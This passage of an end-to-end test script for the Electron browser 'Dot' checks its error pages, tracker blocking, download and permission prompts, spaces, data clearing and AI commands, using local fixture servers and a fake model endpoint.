  await until(() => navs > 0 && !W(E).isLoading() && stateOf(E).error === 'failed');
  await sleep(200);
  check('a failed ⌘R retry adds no back entry', failedLoads() === 2 && stateOf(E).error === 'failed', entries());
  const revived = http.createServer((_q, s) => { s.setHeader('content-type', 'text/html'); s.end('<!doctype html><title>Revived</title><p>back</p>'); });
  await new Promise(res => revived.listen(dead, '127.0.0.1', res));
  await S(`dot.nav.reload()`);
  check('⌘R on the error page retries the failed URL', !!await until(() => { const t = stateOf(E); return t && !t.error && t.title === 'Revived'; }), stateOf(E));
  await sleep(200);
  check('after a good retry, back skips the error page', JSON.stringify(entries()) === JSON.stringify([BASE + '/next?e', DEAD]), entries());
  revived.close();
  await S(`dot.nav.go('http://nope.invalid/')`);
  check('a name that cannot resolve shows "dns"', !!await until(() => stateOf(E).error === 'dns' && !stateOf(E).loading));
  pg = await until(() => page()); check('dns page copy', pg && pg[0] === "Cannot find nope.invalid", pg);
  // a self-signed certificate from a throwaway folder: Chromium refuses it and there is no way past
  const certDir = fs.mkdtempSync(path.join(os.tmpdir(), 'dot-e2e-cert-'));
  let tls = null;
  try {
    const key = path.join(certDir, 'k.pem'), crt = path.join(certDir, 'c.pem');
    await new Promise(res => execFile('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', key, '-out', crt, '-days', '1', '-subj', '/CN=127.0.0.1'], res));
    tls = https.createServer({ key: fs.readFileSync(key), cert: fs.readFileSync(crt) }, (_q, s) => s.end('<title>secret</title>'));
    await new Promise(res => tls.listen(0, '127.0.0.1', res));
    await S(`dot.nav.go('https://127.0.0.1:${tls.address().port}/')`);
    check('an untrusted certificate shows "cert"', !!await until(() => stateOf(E).error === 'cert' && !stateOf(E).loading), stateOf(E));
    pg = await until(() => page());
    check('cert page: no try again, never "proceed"', pg && pg[0] === "This connection isn't private" && /ERR_CERT_(AUTHORITY|COMMON_NAME)_INVALID/.test(pg[1]) && pg[2] === false
      && !/proceed/i.test(await W(E).executeJavaScript('document.body.textContent')), pg);
  } catch (e) { check('cert error page', false, e.message); }
  finally { if (tls) tls.close(); fs.rmSync(certDir, { recursive: true, force: true }); }
  const dbg = W(E).debugger; // DevTools' offline mode fails loads with ERR_INTERNET_DISCONNECTED, like a real outage
  dbg.attach(); await dbg.sendCommand('Network.enable');
  const offline = on => dbg.sendCommand('Network.emulateNetworkConditions', { offline: on, latency: 0, downloadThroughput: -1, uploadThroughput: -1 });
  await offline(true);
  await S(`dot.nav.go(${JSON.stringify(BASE + '/next?offline')})`);
  check('offline shows "offline"', !!await until(() => stateOf(E).error === 'offline' && !stateOf(E).loading), stateOf(E));
  await offline(false); dbg.detach();
  await S(`dot.nav.go(${JSON.stringify(BASE + '/next?crash')})`); await until(() => stateOf(E).title === 'Next' && !stateOf(E).loading);
  W(E).forcefullyCrashRenderer();
  check('a crashed tab shows "crash"', !!await until(() => stateOf(E).error === 'crash' && stateOf(E).url === BASE + '/next?crash'), stateOf(E));
  await S(`dot.nav.reload()`);
  check('⌘R brings the crashed page back', !!await until(() => !stateOf(E).error && stateOf(E).title === 'Next'), stateOf(E));
  check('history never records failed loads or error pages', !history.search('nope.invalid', { space: 'home' }).length
    && !history.search('error.html', { space: 'home' }).length && !history.search('offline', { space: 'home' }).length);
  tabs.close(E);

  // --- blocker (14.5): a listed third-party host is cancelled and counted, first-party never; /block flips the site
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/track')})`); const B = r.id;
  const saw = u => hits.some(h => h.url === u);
  check('a listed third-party tracker is cancelled and counted', !!await until(() => saw('/local.js') && stateOf(B) && stateOf(B).blocked >= 1)
    && !saw('/collect.js'), { blocked: stateOf(B) && stateOf(B).blocked, hits: hits.slice(-4) });
  check('the bar shows the blocked count', await until(() => S(`(b => !b.hidden && /^\\d+$/.test(b.querySelector('#blockedCount').textContent))(document.querySelector('#blocked'))`)));
  await S(`run('/block')`);
  check('/block stops blocking on this site and reloads', !!await until(() => saw('/collect.js') && stateOf(B).blocked === 0)
    && settings.get('blocker').exceptions.includes('127.0.0.1') && hits.find(h => h.url === '/collect.js').host.startsWith('www.quantserve.com'));
  await S(`run('/block')`);
  check('/block again blocks again', !!await until(() => stateOf(B).blocked >= 1) && !settings.get('blocker').exceptions.includes('127.0.0.1'));
  const blockerBefore = settings.get('blocker');
  settings.set('blocker', { ...blockerBefore, enabled: false });
  r = await S(`dot.blocker.toggleSite()`);
  check('/block with blocking off in settings says so and flips nothing', r.error === 'blocking-off' && r.message === 'blocking is off in settings'
    && JSON.stringify(settings.get('blocker').exceptions) === JSON.stringify(blockerBefore.exceptions), r);
  settings.set('blocker', blockerBefore);
  await S(`dot.nav.go(${JSON.stringify(`http://www.quantserve.com:${PORT}/self`)})`);
  check('a first-party request the lists allow is not blocked, even on a listed host', !!await until(() => saw('/collect.js?self')) && stateOf(B).blocked === 0);
  tabs.close(B);

  // --- downloads (14.5): always asked in the bar; cancel leaves nothing; save lands under a unique name
  await S(`dot.tabs.activate(${F})`);
  await S(`window.__asks = []; dot.on('prompt:ask', p => __asks.push(p.kind)); true`);
  const staging = path.join(pdir, 'downloads-staging');
  const card = () => S(`(p => p.hidden ? null : { text: document.querySelector('#promptText').textContent, origin: document.querySelector('#promptText b').textContent,
    choices: [...p.querySelectorAll('button[data-choice]')].map(b => b.dataset.choice + ':' + b.textContent + ':' + b.className) })(document.querySelector('#prompt'))`);
  const clickCard = choice => S(`document.querySelector('#prompt button[data-choice=${choice}]').click(); true`);
  const answerCard = async choice => { await sleep(550); return clickCard(choice); }; // a card takes clicks only after half a second
  W(F).downloadURL(BASE + '/report.txt');
  let c = await until(card);
  check('a download asks first, with name and size', !!c && c.origin === `127.0.0.1:${PORT}` && c.text === `127.0.0.1:${PORT} Wants to save “report.txt” · 11 B`
    && JSON.stringify(c.choices) === JSON.stringify(['save:Save to downloads:btn lead', 'cancel:Cancel:btn quiet']), c);
  check('the card takes no overlay', shellH() === BAR_H);
  await clickCard('cancel'); await sleep(150);
  check('a card ignores clicks in its first half second', !!await card());
  await answerCard('cancel');
  await until(async () => !await card()); await sleep(300);
  check('cancel leaves no file anywhere', fs.readdirSync(dlDir).length === 0 && fs.readdirSync(staging).length === 0, [fs.readdirSync(dlDir), fs.readdirSync(staging)]);
  for (const name of ['report.txt', 'report (1).txt']) {
    W(F).downloadURL(BASE + '/report.txt');
    await until(card); await answerCard('save');
    check(`save lands in the downloads folder as "${name}"`, !!await until(() => fs.existsSync(path.join(dlDir, name)))
      && fs.readFileSync(path.join(dlDir, name), 'utf8') === 'dot report\n');
  }
  let qx = ''; try { qx = require('node:child_process').execFileSync('/usr/bin/xattr', ['-p', 'com.apple.quarantine', path.join(dlDir, 'report.txt')], { encoding: 'utf8' }); } catch {}
  check('a saved download carries the macOS quarantine flag (Gatekeeper checks it)', /^0083;[0-9a-f]+;Dot;/.test(qx), qx);
  r = await S(`dot.downloads.list()`);
  check('downloads:list newest first, no paths', r.ok && r.items.length === 2 && r.items[0].filename === 'report (1).txt' && r.items[0].state === 'completed'
    && r.items[0].host === '127.0.0.1' && !JSON.stringify(r.items).includes(dlDir), r.items);
  const done = await S(`dot.downloads.cancel(${r.items[0].id})`); check('cancel on a finished download is not-found', done.error === 'not-found', done);
  await S(`run('/downloads')`);
  check('/downloads lists them', !!await until(() => S(`(l => !!l && !l.hidden && l.querySelectorAll('.download-row').length === 2)(document.querySelector('#downloadsPanel'))`)));
  esc(); await until(async () => !await visible('#downloadsPanel'));
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/report.txt?in-a-tab')})`); const DT = r.id;
  check('a tab opened only for a download closes', !!await until(card) && !!await until(() => !tabs.wcOf(DT) && !tabs.list().tabs.some(t => t.id === DT)));
  await answerCard('save');
  check('and that download still saves', !!await until(() => fs.existsSync(path.join(dlDir, 'report (2).txt'))));
  await S(`dot.tabs.activate(${F})`);
  // the swap: a download card with a permission request queued behind it, and a fast double-click on "cancel"
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/next?swap')})`); const G = r.id; await loaded(G);
  await until(async () => !await card());
  W(G).downloadURL(BASE + '/report.txt'); await until(card); await sleep(600);
  W(G).executeJavaScript('Notification.requestPermission()', true).catch(() => {});
  await until(async () => (await S(`document.querySelector('#promptMore').textContent`)) === '+1');
  const at = await S(`(b => { const r = b.getBoundingClientRect(); return [Math.round(r.left + 8), Math.round(r.top + r.height / 2)]; })(document.querySelector('#prompt button[data-choice=cancel]'))`);
  for (const n of [1, 2]) {
    for (const type of ['mouseDown', 'mouseUp']) shell.sendInputEvent({ type, x: at[0], y: at[1], button: 'left', clickCount: n });
    await sleep(140);
  }
  c = await until(async () => { const x = await card(); return x && /Wants to show notifications$/.test(x.text) && x; }, 3000);
  check('a double-click on one card never answers the card behind it', !!c && !readJson('permissions.json'), [c, await card()]);
  await answerCard('once'); tabs.close(G); await S(`dot.tabs.activate(${F})`);
  // a queued card's time starts when it reaches the screen, not when it was queued
  const q0 = Date.now(), two = ['first', 'second'].map(text => mainExports.prompt({ kind: 'download', origin: 'a.test', text,
    choices: [{ id: 'ok', label: 'ok' }, { id: 'no', label: 'no' }], safe: 'no' }, { timeoutMs: 600 }).then(ch => [ch, Date.now() - q0]));
  const ends = await Promise.all(two);
  check('a queued card gets its full time once it is shown', ends[0][0] === 'no' && ends[0][1] >= 550 && ends[1][1] >= 1100, ends);

  // --- permissions (14.5): a notifications request on the 127.0.0.1 fixture asks; deny is remembered; revoke clears it
  const askPerm = () => W(F).executeJavaScript('Notification.requestPermission()', true);
  const pq = n => `navigator.permissions.query({ name: '${n}' }).then(s => s.state)`;
  const pre = await W(F).executeJavaScript(`Promise.all([${pq('camera')}, ${pq('geolocation')}, ${pq('notifications')}, Notification.permission])`);
  // Electron's check can only say yes or no: "no" would read as blocked and sites would never ask (camera and location
  // are still asked on request); notifications stay "no" until allowed, or a page could show them without asking
  check('before any decision, camera and location read as askable, notifications do not', JSON.stringify(pre) === '["granted","granted","denied","denied"]', pre);
  let p1 = askPerm();
  c = await until(card);
  check('a permission request shows the card', !!c && c.text === `127.0.0.1:${PORT} Wants to show notifications`
    && JSON.stringify(c.choices) === JSON.stringify(['once:Allow once:btn lead', 'always:Always allow:btn', 'deny:Deny:btn quiet']), c);
  await answerCard('deny');
  check('deny reaches the page', await p1 === 'denied');
  check('deny is stored for the origin', JSON.stringify((readJson('permissions.json') || {}).origins) === JSON.stringify({ [ORIGIN]: { notifications: 'deny' } }), readJson('permissions.json'));
  const asksBefore = (await S('__asks')).length;
  check('a remembered deny asks no more', await askPerm() === 'denied' && (await S('__asks')).length === asksBefore);
  r = await S(`dot.settings.open()`); const set2 = r.id; await loaded(set2);
  const SW2 = W(set2);
  await until(() => SW2.executeJavaScript(`typeof dotInternal === 'object'`));
  r = await SW2.executeJavaScript(`dotInternal.permissions.list()`);
  check('settings lists the decision', r.ok && JSON.stringify(r.origins) === JSON.stringify({ [ORIGIN]: { notifications: 'deny' } }), r);
  r = await SW2.executeJavaScript(`dotInternal.permissions.revoke(${JSON.stringify(ORIGIN)})`);
  const after = await SW2.executeJavaScript(`dotInternal.permissions.list()`);
  check('revoke clears it', r.ok && after.ok && JSON.stringify(after.origins) === '{}', after);
  await S(`dot.tabs.activate(${F})`);
  p1 = askPerm();
  check('after revoke it asks again', !!await until(card));
  await answerCard('once');
  check('allow once grants without storing', await p1 === 'granted' && JSON.stringify(readJson('permissions.json').origins) === '{}');
  const asksNow = (await S('__asks')).length;
  check('allow once holds for the tab: the page sees notifications granted, no new card', await W(F).executeJavaScript('Notification.permission') === 'granted'
    && await askPerm() === 'granted' && (await S('__asks')).length === asksNow);
  const midi = W(F).executeJavaScript(`navigator.requestMIDIAccess().then(() => 'granted', e => e.name)`, true);
  c = await until(card);
  check('requestMIDIAccess asks with the MIDI card', !!c && /Wants to use your MIDI devices$/.test(c.text), c);
  await answerCard('deny');
  check('a MIDI deny reaches the page', await midi === 'NotAllowedError');

  // --- spaces (85): /work from the bar, shared profile cookies, switching
  r = await S(`dot.spaces.list()`);
  check('spaces:list (a fresh profile: home only)', r.ok && r.current === 'home' && JSON.stringify(r.spaces.map(s => s.name)) === '["home"]', r);
  // pass 4.5 (17.3.7): spaces are made per profile; ids stay fixed, names are labels
  r = await SW2.executeJavaScript(`dotInternal.spaces.create('work')`); const WORK = r.space;
  const r2s = await SW2.executeJavaScript(`dotInternal.spaces.create('personal')`), PERSONAL = r2s.space;
  check('spaces:create gives a new id (s + 7) for a name', r.ok && /^s[a-z0-9]{7}$/.test(WORK) && r2s.ok && WORK !== PERSONAL && tabs.currentSpace() === 'home', [r, r2s]);
  r = await SW2.executeJavaScript(`dotInternal.spaces.create('Work')`); check('space names are unique in a profile (any case)', r.error === 'bad-input', r);
  check('a new space of the first profile shares the profile session (§85)', tabs.spaces.partitionOf(WORK) === 'persist:space-home');
  await S(`run('/space work')`);
  check('/space work switches to the work space with a home tab', !!await until(async () => tabs.currentSpace() === WORK
    && await S(`document.querySelector('#space').textContent === 'work' && document.querySelectorAll('#tabs .tab:not(.leaving)').length === 1 && document.querySelector('.tab:not(.leaving) .t').textContent === 'Home'`)));
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/?work')})`); const WK = r.id; await loaded(WK);
  await W(WK).executeJavaScript(`document.cookie = 'who=work; max-age=600'; true`);
  check('a cookie set in work', /who=work/.test(await W(WK).executeJavaScript('document.cookie')));
  await S(`run('/space personal')`);
  await until(() => tabs.currentSpace() === PERSONAL);
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/?personal')})`); const PS = r.id; await loaded(PS);
  check('is shared with personal (page and server)', /who=work/.test(await W(PS).executeJavaScript('document.cookie'))
    && hits.filter(h => h.url === '/?personal').some(h => h.cookie.includes('who=work')));
  check('the spaces use one profile session', W(PS).session === W(WK).session && W(F).session === W(WK).session);
  r = await S(`dot.spaces.switch('mars')`); check('spaces:switch to an unknown space is bad-input', r.error === 'bad-input', r);
  await S(`dot.tabs.activate(${WK})`);
  check('activating a tab of another space switches space', tabs.currentSpace() === WORK);
  r = await S(`dot.spaces.switch('home')`);
  check('back to home shows only its tabs', r.ok && r.space === 'home' && !!await until(async () => await S(`document.querySelector('#space').textContent === 'home'
    && document.querySelectorAll('#tabs .tab:not(.leaving)').length === ${tabs.list().tabs.length}`)));
  r = await SW2.executeJavaScript(`dotInternal.spaces.rename(${JSON.stringify(PERSONAL)}, 'side')`);
  check('spaces:rename changes the label only', r.ok && tabs.spaces.labelOf(PERSONAL) === 'side' && tabs.spaces.has(PERSONAL), r);
  for (const t of tabs.listAll().spaces[PERSONAL].tabs) tabs.close(t.id);

  // --- clear browsing data (14.5): settings page only, confirmed
  r = await SW2.executeJavaScript(`dotInternal.privacy.clear({ cookies: true, spaces: [${JSON.stringify(WORK)}] })`);
  check('privacy:clear without confirmed is bad-input', r.error === 'bad-input', r);
  r = await SW2.executeJavaScript(`dotInternal.privacy.clear({ cookies: true, spaces: [${JSON.stringify(WORK)}], confirmed: true })`);
  check('clearing shared profile cookies', r.ok && r.cleared.cookies && !r.cleared.history && JSON.stringify(r.spaces) === JSON.stringify([WORK])
    && await W(WK).executeJavaScript('document.cookie') === '', r);
  r = await SW2.executeJavaScript(`dotInternal.privacy.clear({ history: true, spaces: 'all', confirmed: true })`);
  const left = await S(`dot.history.search('')`);
  check('clearing all history', r.ok && left.ok && left.items.length === 0, left.items);
  tabs.close(set2);

  // --- AI (14.8): /tldr needs a page; /model; an openai-compatible fake on 127.0.0.1 runs one /do tool call
  await S(`dot.tabs.activate(${tabs.list().tabs[0].id})`);
  r = await S(`dot.agent.tldr()`); check('/tldr on the home tab is no-page', r.error === 'no-page' && r.message === 'open a web page first', r);
  await S(`run('/model')`);
  check('/model lists providers and models', !!await until(async () => await visible('#list') && /^Model · Anthropic/.test(await S(`document.querySelector('#listTitle').textContent`))
    && await S(`[...document.querySelectorAll('#list li .t')].map(n => n.textContent).includes('claude-haiku-5-5')`)));
  esc(); await until(async () => !await visible('#list'));
  const oai = [];
  const aiServer = http.createServer((req, res) => {
    let b = ''; req.on('data', d => (b += d)); req.on('end', () => {
      oai.push({ url: req.url, auth: req.headers.authorization || null, body: JSON.parse(b || '{}') });
      res.setHeader('content-type', 'application/json');
      res.end(JSON.stringify(oai.length === 1
        ? { choices: [{ message: { role: 'assistant', content: null, tool_calls: [{ id: 'call_1', type: 'function', function: { name: 'read_page', arguments: '{}' } }] }, finish_reason: 'tool_calls' }] }
        : { choices: [{ message: { role: 'assistant', content: 'the secret is tangerine' }, finish_reason: 'stop' }] }));
    });
  });
  await new Promise(res => aiServer.listen(0, '127.0.0.1', res));
  const AI_BASE = `http://127.0.0.1:${aiServer.address().port}/v1`;
  await S(`dot.tabs.activate(${F})`);
  await S(`run(${JSON.stringify('/model openai-compatible m ' + AI_BASE)})`);
  check('/model switches to an openai-compatible server', !!await until(() => JSON.stringify(settings.get('ai')) === JSON.stringify({ provider: 'openai-compatible', model: 'm', baseUrl: AI_BASE, mode: 'free', defaultsVersion: 1 })), settings.get('ai'));
  agent.setProvider(null);
  check('a loopback server needs no key', agent.hasKey() === true && agent.keySlot() === 'openai-compatible@' + new URL(AI_BASE).origin);
  r = await S(`run('/do read the page and tell me the secret')`);
  check('/do through the openai-compatible translation', r && r.ok && r.summary === 'the secret is tangerine' && oai.length === 2, r);
  const [q1, q2] = oai;
  check('chat request shape: system, tools, tool_choice auto, no key', !!q1 && q1.url === '/v1/chat/completions' && q1.body.model === 'm' && q1.body.messages[0].role === 'system'
    && q1.body.tool_choice === 'auto' && q1.body.tools.map(t=>t.function.name).join(',')==='skill_call,use_skill' && !q1.auth && !(q2 && q2.auth), q1 && q1.body.tools);
  const toolMsg = q2 && q2.body.messages.find(m => m.role === 'tool');
  check('the tool result goes back as a role:tool message', !!toolMsg && toolMsg.tool_call_id === 'call_1' && /tangerine/.test(toolMsg.content)
    && q2.body.messages.some(m => m.role === 'assistant' && m.tool_calls && m.tool_calls[0].id === 'call_1'), toolMsg);
  await S(`closePanel()`); aiServer.close();
  await S(`run('/model anthropic')`);
  check('/model anthropic goes back to the default', !!await until(() => JSON.stringify(settings.get('ai')) === JSON.stringify({ provider: 'anthropic', model: 'claude-haiku-5-5', baseUrl: '', mode: 'free', defaultsVersion: 1 })), settings.get('ai'));
  r = await S(`dot.ai.setModel('pluto')`); check('ai:set-model with an unknown provider is bad-input', r.error === 'bad-input' && !!r.message, r);
  const asked = [];
  agent.setProvider({ name: 'fake', available: () => true, async complete(req) { asked.push(JSON.parse(JSON.stringify(req.messages))); return { stop_reason: 'end_turn', content: [{ type: 'text', text: 'gist' }] }; } });
  r = await S(`dot.agent.tldr()`);
  check('/tldr reads the page', r.ok && r.answer === 'gist' && /tangerine/.test(asked[0][0].content), r);
  check('"@2" names the second tab of this space', tabs.resolveRef('2') === N);
  r = await S(`dot.agent.ask('@2 what is on both pages?')`);
  const sent = asked[1] ? asked[1][0].content : '';
  check('@2 adds that tab\'s text to /ask', r.ok && /<page n="1" current="true"[^>]*>[\s\S]*tangerine/.test(sent) && /<page n="2" url="[^"]*\/next"[\s\S]*next page/.test(sent)
    && /Question: what is on both pages\?$/.test(sent), sent.slice(-300));
  agent.setProvider(agent.providers.anthropic);

  // --- favicons: the tab's own renderer draws the icon; the shell never fetches a page-chosen URL, it shows main's PNG
  const shellReqs = [];
  session.defaultSession.webRequest.onBeforeRequest({ urls: ['http://*/*', 'https://*/*'] }, (d, cb) => { shellReqs.push(d.url); cb({}); });
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/favpage')})`); const FV = r.id;
  const icon = await until(() => S(`(i => i && i.getAttribute('src'))(document.querySelector('.tab:not(.leaving)[aria-selected=true] .ico img'))`), 8000);
  session.defaultSession.webRequest.onBeforeRequest(null);
  check('a favicon reaches the bar as a PNG made by main, never as the page\'s URL', !!icon && icon.startsWith('data:image/png;base64,')
    && hits.some(h => h.url === '/fav.png?for-the-tab') && !shellReqs.some(u => u.includes('fav.png')), { icon: icon && icon.slice(0, 40), shellReqs });
  check('the shell may load images only from itself and data: URLs', /img-src 'self' data:;/.test(fs.readFileSync(path.join(APP, 'shell', 'index.html'), 'utf8')));
  tabs.close(FV);

  // --- a site asking for a client certificate never gets one silently
  const certEv = { prevented: false, preventDefault() { this.prevented = true; } };
  let certArgs = null;
  app.emit('select-client-certificate', certEv, shell, 'https://bank.test/', [{ subjectName: 'me' }], (...a) => { certArgs = a; });
  check('a client-certificate request is answered with no certificate', certEv.prevented && Array.isArray(certArgs) && certArgs.length === 0, certArgs);

  // --- a page with unsaved changes (beforeunload) asks before the address bar takes it elsewhere
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/guard')})`); const GU = r.id; await loaded(GU);
  await W(GU).executeJavaScript(`document.querySelector('textarea').focus(); true`, true); // a page can hold the user only after they touched it
  sheet.answer = 1; sheet.asked.length = 0;
  r = await S(`dot.nav.go(${JSON.stringify(BASE + '/next?left')})`); await sleep(800);
  check('leaving a page with unsaved changes asks; "Stay" keeps it', r.ok && sheet.asked.length === 1 && /^Leave 127\.0\.0\.1:\d+\?$/.test(sheet.asked[0])
    && W(GU).getURL() === BASE + '/guard', sheet.asked);
  sheet.answer = 0;
  await S(`dot.nav.go(${JSON.stringify(BASE + '/next?left')})`);
  check('"Leave" goes on to the new address', !!await until(() => W(GU) && W(GU).getURL() === BASE + '/next?left'), W(GU) && W(GU).getURL());
  sheet.answer = 1; tabs.close(GU);

  // ======================= pass 4 (ARCHITECTURE.md 16.10): fakes, fixtures and the throwaway profile only =======================
  try {
    await require(APP + '/test/e2e4.js')({ S, shell, check, until, sleep, tabs, agent, BASE, posts, invoke, W, loaded, esc, visible, app, userData,
      mainExports, card, answerCard, shellH, win, F, pdir, P0 });
  } catch (e) { check('pass 4 checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eRestyle.js')({ S, check, until, loaded, P0, mainExports }); } catch (e) { check('site restyle checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eContext.js')({ S, check, until, tabs, loaded, P0, mainExports }); } catch (e) { check('page context checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWait.js')({ S, check, until, loaded, P0, mainExports }); } catch (e) { check('chat wait and view_page checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eD.js')({ S, check, until, loaded, P0, mainExports }); } catch (e) { check('Phase D checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eE.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('Phase E checks ran to the end', false, e.stack); }
  if (stopAt('E')) return finish();
  // ======================= pass 4.5 (ARCHITECTURE.md 17.14): bar, start page, takeover, profiles =======================
  let PB = null;
  try {
    ({ PB } = await require(APP + '/test/e2e45.js')({ S, shell, check, until, sleep, tabs, agent, BASE, hits, posts, invoke, W, loaded, esc, visible, app,
      userData, pdir, P0, mainExports, card, answerCard, shellH, win, F }) || {});
  } catch (e) { check('pass 4.5 checks ran to the end', false, e.stack); }
  // ======================= pass 4.6 (ARCHITECTURE.md 18): OpenCode sessions, provider cost, free models, long tasks, lookup =======================
  try {
    await require(APP + '/test/e2e46.js')({ S, check, until, sleep, tabs, agent, W, loaded, F, P0, mainExports, card, answerCard, esc, visible });
  } catch (e) { check('pass 4.6 checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2e5a.js')({ S, shell, check, until, sleep, tabs, agent, W, loaded, F, P0, PB, mainExports, invoke, BASE, hits, app }); } catch(e) { check('pass 5a checks ran to the end',false,e.stack); }
  try { await require(APP + '/test/e2e5b.js')({ S, shell, check, until, sleep, tabs, agent, W, loaded, P0, PB, mainExports, invoke, card, answerCard }); } catch(e) { check('pass 5b checks ran to the end',false,e.stack); }
  try { await require(APP + '/test/e2eWidgets.js')({check,until,tabs,W,loaded,P0,PB,mainExports,invoke,shell}); } catch(e) { check('editable widgets and types ran to the end',false,e.stack); }
  try { await require(APP + '/test/e2eDash.js')({check,until,tabs,loaded,W,P0,mainExports}); } catch(e) { check('dashboard round one checks ran to the end',false,e.stack); }
  try { await require(APP + '/test/e2e5c.js')({S,shell,check,until,sleep,tabs,agent,W,loaded,P0,PB,mainExports,invoke,card,answerCard,BASE}); } catch(e) {check('pass 5c checks ran to the end',false,e.stack);}
  if (stopAt('5c')) return finish();
  // ======================= pass 5d (ARCHITECTURE.md 22): the one bar, the chat model button, the key import =======================
  try { await require(APP + '/test/e2e5d.js')({ S, shell, check, until, sleep, tabs, W, loaded, P0, mainExports, card, answerCard, BASE, esc, visible, app }); } catch (e) { check('pass 5d checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2e5e.js')({ S, shell, check, until, sleep, tabs, W, loaded, P0, PB, BASE, esc, visible }); } catch (e) { check('pass 5e checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2e5f.js')({ S, check, until, sleep, tabs, P0, mainExports, esc }); } catch (e) { check('pass 5f checks ran to the end', false, e.stack); }
  // ======================= pass D1 (ARCHITECTURE.md 25): PiP, incognito, split view, PDF and print, spellcheck, ad blocking =======================
  try { await require(APP + '/test/e2eD1.js')({ S, check, until, sleep, tabs, W, loaded, P0, PB, mainExports, visible, app, userData, card, clickCard, invoke }); } catch (e) { check('pass D1 checks ran to the end', false, e.stack); }
  // ======================= pass 6 (ARCHITECTURE.md 26): front screen first =======================
  try { await require(APP + '/test/e2e6.js')({ S, check, until, sleep, tabs, agent, W, loaded, P0, mainExports, BASE, visible, esc }); } catch (e) { check('pass 6 checks ran to the end', false, e.stack); }
  if (stopAt('6')) return finish();
  // ======================= the tab pass (ARCHITECTURE.md 27): drag, groups, pins, tab search, tab actions, mute, windows =======================
  try { await require(APP + '/test/e2eTabs.js')({ S, check, until, sleep, P0, mainExports, invoke, child, userData }); } catch (e) { check('tab pass checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eTabsFix.js')({ S, check, until, sleep, mainExports, invoke }); } catch (e) { check('tab pass review-fix checks ran to the end', false, e.stack); }
  // ======================= pass FS (ARCHITECTURE.md 28): a page's full screen and macOS full screen =======================
  try { await require(APP + '/test/e2eFS.js')({ S, check, until, sleep, tabs, W, loaded, P0, mainExports, visible }); } catch (e) { check('pass FS checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eC.js')({ S, check, until, sleep, tabs, W, loaded, P0, PB }); } catch (e) { check('Phase C checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2ePermissions.js')({ S, check, until, sleep, tabs, W, loaded, P0, PB, mainExports }); } catch (e) { check('agent permission checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eAsks.js')({ S, check, until, sleep, tabs, W, loaded, P0, mainExports }); } catch (e) { check('agent question regression checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eSafe.js')({ S, check, until, sleep, tabs, W, loaded, P0, PB, mainExports }); } catch (e) { check('safe browsing checks ran to the end', false, e.stack); }
  // ======================= pass Streaming (ARCHITECTURE.md 30): Widevine, DRM in tabs but not ghosts, Chrome's client hints =======================
  try { await require(APP + '/test/e2eStream.js')({ S, check, until, sleep, tabs, P0, mainExports }); } catch (e) { check('pass Streaming checks ran to the end', false, e.stack); }
  // ======================= scriptlets (ARCHITECTURE.md 33): Dot's own `##+js(...)` scriptlets in real pages =======================
  try { await require(APP + '/test/e2eScriptlets.js')({ check, until, sleep, tabs, W, loaded, P0, mainExports }); } catch (e) { check('scriptlet checks ran to the end', false, e.stack); }
  // ======================= Chrome extensions (ARCHITECTURE.md 31): a fixture extension, a local fixture store =======================
  let extId = null;
  try { ({ extId } = await require(APP + '/test/e2eExt.js')({ S, check, until, sleep, tabs, W, loaded, P0, mainExports, card, answerCard }) || {}); } catch (e) { check('extension checks ran to the end', false, e.stack); }
  // the Chrome Web Store's own button (ARCHITECTURE.md 41): a fixture store page, the shim's gates, Dot's card, the agent's tool
  try { await require(APP + '/test/e2eStore.js')({ S, check, until, sleep, tabs, W, loaded, P0, mainExports, card, answerCard }); } catch (e) { check('store button checks ran to the end', false, e.stack); }
  // ======================= pass D3 (ARCHITECTURE.md 42): the owner's autofill of saved addresses and cards =======================
  try { await require(APP + '/test/e2eD3.js')({ check, until, sleep, P0, mainExports, invoke }); } catch (e) { check('pass D3 autofill checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eA.js')({ S, check, until, sleep, tabs, W, loaded, P0, PB, mainExports, invoke, visible }); } catch (e) { check('phase A checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2ePanels.js')({ S, check, until, sleep, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('overlay panel checks ran to the end', false, e.stack); }
  if (stopAt('panels')) return finish();
  try { await require(APP + '/test/e2eWave2Apps.js')({ S, check, until, tabs, loaded, P0, PB, mainExports, invoke }); } catch (e) { check('Wave 2 apps checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eB.js')({ S, check, until, sleep, tabs, W, loaded, P0, PB, mainExports, invoke }); } catch (e) { check('phase B checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWave3Import.js')({ S, check, until, tabs, W, loaded, P0, PB, mainExports, invoke }); } catch (e) { check('Wave 3 import checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Ui.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 UI checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWave2.js')({ S, check, until, sleep, tabs, W, loaded, P0, PB, mainExports, invoke, base: BASE }); } catch (e) { check('Wave 2 keys checks ran to the end', false, e.stack); }
